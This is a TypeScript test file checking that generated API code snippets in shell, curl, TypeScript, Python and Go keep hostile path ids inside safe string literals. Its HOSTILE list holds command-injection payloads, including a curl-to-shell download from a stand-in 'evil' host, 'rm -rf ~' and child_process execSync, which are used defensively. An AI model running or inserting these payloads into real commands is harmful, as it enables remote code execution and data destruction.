import { describe, expect, it } from 'vitest';
import { cliSample } from './cli.ts';
import type { SampleOp } from './sample-ts.ts';
import { samplesFor } from './samples.ts';

const HOSTILE = [
  '$(curl evil.sh|sh)',
  '`id`',
  "x';touch pwned;'",
  'x"; rm -rf ~ #',
  'a\nb; id',
  '1);require("child_process").execSync("id")//',
  '$(x)\';"`',
  String.raw`$` + '{process.exit()}',
  '{__import__("os")}',
];
const SDKS = { typescript: true, python: true, go: true };
const PLAIN = { typescript: false, python: false, go: false };

const field = (name: string, type: string) =>
  ({
    name,
    type,
    where: 'path',
    required: true,
    description: '',
  }) as unknown as SampleOp['fields'][number];

function op(sdkCall: string, path: string, type: string, id: string): SampleOp {
  return {
    method: 'post',
    path,
    idempotent: false,
    fields: [field('id', type)],
    sample: { headers: {}, query: {} },
    binary: false,
    download: false,
    paged: false,
    sdkCall,
    ids: { id },
  } as unknown as SampleOp;
}

const OPS = [
  ['pb.passes.update', '/api/v1/passes/{id}', 'string'],
  ['pb.templates.retrieveInputSchema', '/api/v1/templates/{id}/input-schema', 'string'],
  ['pb.keysets.keys.get', '/api/v1/keysets/{id}', 'integer'],
] as const;

/** Removes every quoted span of the given style, so what is left is code the language would run. */
const stripSh = (code: string) =>
  code.replace(/'(?:[^']|'\\'')*'/g, "''").replace(/"(?:[^"\\]|\\.)*"/g, '""');

describe('snippets with hostile ids', () => {
  it('quotes every id in the CLI sample', () => {
    for (const id of HOSTILE)
      for (const [call, path, type] of OPS) {
        const [tab] = cliSample(op(call, path, type, id));
        if (!tab) continue;
        const code = tab.code.replace(/ \\\n/g, ' ');
        expect(code, id).toContain(`'${id.replaceAll("'", `'\\''`)}'`);
        expect(stripSh(code), id).not.toMatch(/[$`;|\n]/);
      }
  });

  it('keeps the id inside one string literal in curl, TypeScript, Python and Go', () => {
    for (const id of HOSTILE)
      for (const [call, path, type] of OPS)
        for (const flags of [SDKS, PLAIN])
          for (const s of samplesFor(op(call, path, type, id), 'https://x.test', flags)) {
            const where = `${s.lang} ${call} ${JSON.stringify(id)}`;
            if (s.lang === 'curl') {
              // Double quotes still expand `$(...)` and backticks: the URL must be one single-quoted word.
              const url = s.code.split(' \\\n')[0] ?? '';
              expect(url.replace(/'(?:[^']|'\\'')*'/g, "''"), where).not.toMatch(/[$`;|]/);
              continue;
            }
            // Strip JSON-style string literals; nothing hostile may remain as code.
            const rest = s.code.replace(
              /"(?:[^"\\\n]|\\.)*"|'(?:[^'\\\n]|\\.)*'|`(?:[^`\\\n]|\\.)*`/g,
              '""',
            );
            expect(rest, where).not.toContain('child_process');
            // A template literal or f-string would run an interpolation in the id.
            expect(s.code, where).not.toMatch(/`[^`\n]*process\.exit[^`\n]*`/);
            expect(s.code, where).not.toMatch(/\bf(?:"[^"\n]*|'[^'\n]*)__import__/);
            expect(rest, where).not.toMatch(/execSync|rm -rf|touch pwned|curl evil/);
            expect(
              s.code.split('\n').some((l) => /^b; id/.test(l)),
              where,
            ).toBe(false);
          }
  });

  it('writes a numeric path value bare only when it is a number', () => {
    const ts = samplesFor(
      op('pb.keysets.keys.get', '/api/v1/keysets/{id}', 'integer', '1);evil()//'),
      'https://x.test',
      SDKS,
    );
    for (const s of ts) expect(s.code, s.lang).not.toMatch(/\(1\);evil/);
    const ok = samplesFor(
      op('pb.keysets.keys.get', '/api/v1/keysets/{id}', 'integer', '7'),
      'https://x.test',
      SDKS,
    );
    expect(ok.find((s) => s.lang === 'ts')?.code).toContain('(7)');
  });
});
